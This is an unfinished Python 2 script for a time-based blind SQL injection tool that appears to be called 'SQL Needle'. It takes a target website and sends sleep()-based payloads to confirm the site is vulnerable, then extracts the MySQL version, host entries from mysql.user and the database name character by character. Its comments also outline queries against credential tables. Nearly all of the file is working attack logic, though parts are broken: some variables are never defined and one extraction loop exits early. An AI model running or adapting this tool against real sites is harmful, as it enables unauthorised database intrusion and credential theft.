import requests
import os
import sys

sys.dont_write_bytecode = True

from DBMS.Mssql import Version as MssqlVersion
from DBMS.Mssql import Login as MssqlLogin
from DBMS.Mssql import Databases as MssqlDatabases

from DBMS.Mysql import Version as MysqlVersion
from DBMS.Mysql import Login as MysqlLogin
from DBMS.Mysql import Databases as MysqlDatabases
  
from DBMS.Oracle import Version as OracleVersion
from DBMS.Oracle import Login as OracleLogin
from DBMS.Oracle import Databases as OracleDatabases

def TimeBased():
	FullDone = False
	VerDone = False
	UserInfoDone = False
	DBsDone = False
	DBDone = False
	bVal_Getting = False

	Databases = []
	Tables = []
	NumberKeyboard = ['0','1','2','3','4','5','6','7','8','9']
	loweralphabetKeyboard = ['a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z']
	upperalphabetKeyboard = ['A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z']
	symbolsKeyboard = ['_','-','.','+','*','/','\\']

	DBLenth = 0
	FoundChr = 0
	NotFoundChr = 0
	
	Version = ""
	Host = ""
	User = ""
	Password = ""
	Database = ""
	Table = ""
	sleepTxt =  "sleep(" + str(Avg) + ")"

	#BEGIN Checking 1
	Payload = "/**/and/**/" + sleepTxt
	req = requests.get(website + Payload)
	reqStat = "Not vuln"
	reqTime = int(req.elapsed.total_seconds())  
	print str(reqTime) + "|" + str(Avg)
	if reqTime >= Avg:
		reqStat = "Vuln"
		print("Payload: " + Payload + " | Status: " + reqStat)
		limit = 1
		x = 0
		while bVal_Getting == False:	
			if x == len(VersionKeyboard):
				print("Finshed version info")
				VerDone = True
				bVal_Getting = True
			elif Version == "0000":
				print("It is false postive")
				bVal_Getting = True			
			else:
				Payload = "/**/and/**/(select " + sleepTxt + ")/**/and/**/(substring(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
				req = requests.get(website +  Payload)
		
				if int(req.elapsed.total_seconds()) >= int(Avg):
					print "Getting version Step: " + str(int(req.elapsed.total_seconds())) + "|" + str(Avg)
					Version += VersionKeyboard[x]
					print("Payload: " + Payload + " | Version: " + Version)
					limit += 1
					x = -1
			x += 1
	else:
		print("Payload: " + Payload + " | Status: " + reqStat)

	bVal_Getting = False
	print("--------------------------------------------------------------------------------------------")
	#END Checking 1

	#BEGIN Hacking Getting host/user/password 1
	if reqStat == "Vuln":
		#SELECT host, user, password FROM mysql.user
		#root
		#and (select sleep(2)) and (select substring(host,1,1) from mysql.user) = 'r'
		#password
		#and (select sleep(2)) and (select substring(host,1,1) from mysql.user) = ''
		while UserInfoDone == False:

			#host
			#and (select sleep(2)) and (select substring(host,1,1) from mysql.user) = 'l'
			x = 0
			limit = 1
			while bVal_Getting == False:

				if x == len(Keyboard):
					bVal_Getting = True
					print Host
					exit()
				
				Payload = "/**/and/**/(select/**/" + sleepTxt + ")/**/and/**/(select substring(host," + str(limit) + ",1)/**/from/**/mysql.user)/**/=/**/'" + Keyboard[x] + "')"
				req = requests.get(website + Payload)
				reqTime = int(req.elapsed.total_seconds()) 
				print str(int(req.elapsed.total_seconds())) + "|" + str(Avg)
				print Payload
			
				if reqTime >= Avg:
					print "Getting host Step: " + str(int(req.elapsed.total_seconds())) + "|" + str(Avg)
					Host += Keyboard[x]
					print("Payload: " + Payload + " | Host: " + Host)
					limit += 1
					x = -1
				x += 1

			bVal_Getting = False
			limit = 0

	bVal_Getting = False
	print("--------------------------------------------------------------------------------------------")
	#END Hacking Getting host/user/password 1

	#BEGIN Hacking Getting databases 1
	if reqStat == "Vuln":
		#Payload = "/**/and/**/(select/**/sleep(3)/**/from/**/dual/**/where/**/database()/**/like/**/'exampl______')"
		#Payload = "/**/and/**/(select/**/sleep(3)/**/from/**/dual/**/where/**/(select length(database()) = 8))	"
		while DBDone == False:

			while bVal_Getting == False:
				Payload = "/**/and/**/(select/**/" + sleepTxt + "/**/from/**/dual/**/where/**/database()/**/like/**/'" + ("_" * DBLenth) + "')"
				req = requests.get(website + Payload)
				reqTime = int(req.elapsed.total_seconds()) 
				if reqTime >= Avg:
					print "Database Lenth: " + str(DBLenth)
					bVal_Getting = True
				else:
					DBLenth += 1

			bVal_Getting = False
			limit = 0
			NotFoundChr = DBLenth -1
			while bVal_Getting == False:

				Payload = "/**/and/**/(select/**/" + sleepTxt + "/**/from/**/dual/**/where/**/database()/**/like/**/'" + Database + Keyboard[limit] + ("_" * NotFoundChr) + "')"
				req = requests.get(website + Payload)
				reqTime = int(req.elapsed.total_seconds()) 

				#print Payload
				#print str(int(req.elapsed.total_seconds())) + "|" + str(int(Avg))
				if reqTime >= Avg:
					print str(int(req.elapsed.total_seconds())) + "|" + str(Avg)
					print Payload + " | " + Database + Keyboard[limit] + ("_" * NotFoundChr)
					NotFoundChr -= 1
					Database += Keyboard[limit]
					limit = 0
					if NotFoundChr == -1:
						bVal_Getting = True
						DBDone = True
				else:
					limit += 1

	print Database
	#END Hacking Getting databases 1
	#SELECT schema_name FROM information_schema.schemata;
	
	#select substring(table_name,1,1) from information_schema.tables where table_schema = database() LIMIT 1;

	return
			
########################################################################################################			
def OrgTime():
	global SiteTime
	global Avg

	req = requests.get(website)	
	SiteTime = int(req.elapsed.total_seconds())
	print "Web Site : " + website
	print "Site Time : " + str(SiteTime)

	DefAvg = 5
	try:
		AvgIn = int(raw_input("Average time defualt is " + str(DefAvg) + " : "))
	except:
		AvgIn = DefAvg	
	if AvgIn <= 0:
		AvgIn = DefAvg
	Avg = AvgIn


def main():	
	global website
	global Based

	bVal_Website = False
	while bVal_Website == False:
		website = raw_input("website: ")
		if website.strip() != "":
			try:
				requests.get(website)
				bVal_Website = True
			except:
				print('Website not found .. plz try again(add http:// | https:// )')

	bVal_Based = False
	while bVal_Based == False:
		Based = raw_input("Based On \n1 Bool \n2 Time \nChoose: ")
		if Based.lower() == "bool" or Based == "1":
			os.system('cls' if os.name.lower() == 'nt' else 'clear')
			LOGO()
			bVal_Based = True
			#print("Bool Based")
			#BoolenBased()
		elif Based.lower() == "time" or Based == "2":
			os.system('cls' if os.name.lower() == 'nt' else 'clear')
			LOGO()
			bVal_Based = True
			#print("Time Based")
 			OrgTime()
			TimeBased()		
		else:
			print("Make sure its correct")

def LOGO():
	print("\n")
	print(" $$$$$$\   $$$$$$\  $$\             $$\   $$\                           $$\ $$\           ")
	print("$$  __$$\ $$  __$$\ $$ |            $$$\  $$ |                          $$ |$$ |          ")
	print("$$ /  \__|$$ /  $$ |$$ |            $$$$\ $$ | $$$$$$\   $$$$$$\   $$$$$$$ |$$ | $$$$$$\  ")
	print("\$$$$$$\  $$ |  $$ |$$ |            $$ $$\$$ |$$  __$$\ $$  __$$\ $$  __$$ |$$ |$$  __$$\ ")
	print(" \____$$\ $$ |  $$ |$$ |            $$ \$$$$ |$$$$$$$$ |$$$$$$$$ |$$ /  $$ |$$ |$$$$$$$$ |")
	print("$$\   $$ |$$ $$\$$ |$$ |            $$ |\$$$ |$$   ____|$$   ____|$$ |  $$ |$$ |$$   ____|")
	print("\$$$$$$  |\$$$$$$ / $$$$$$$$\       $$ | \$$ |\$$$$$$$\ \$$$$$$$\ \$$$$$$$ |$$ |\$$$$$$$\ ")
	print(" \______/  \___$$$\ \________|      \__|  \__| \_______| \_______| \_______|\__| \_______|")
	print("               \___|                                                                      ")
	print("\n")
		
if __name__ == '__main__':
	try:
		main()
	except KeyboardInterrupt:
		print("\nExiting")
		OracleLogin.test()
		exit()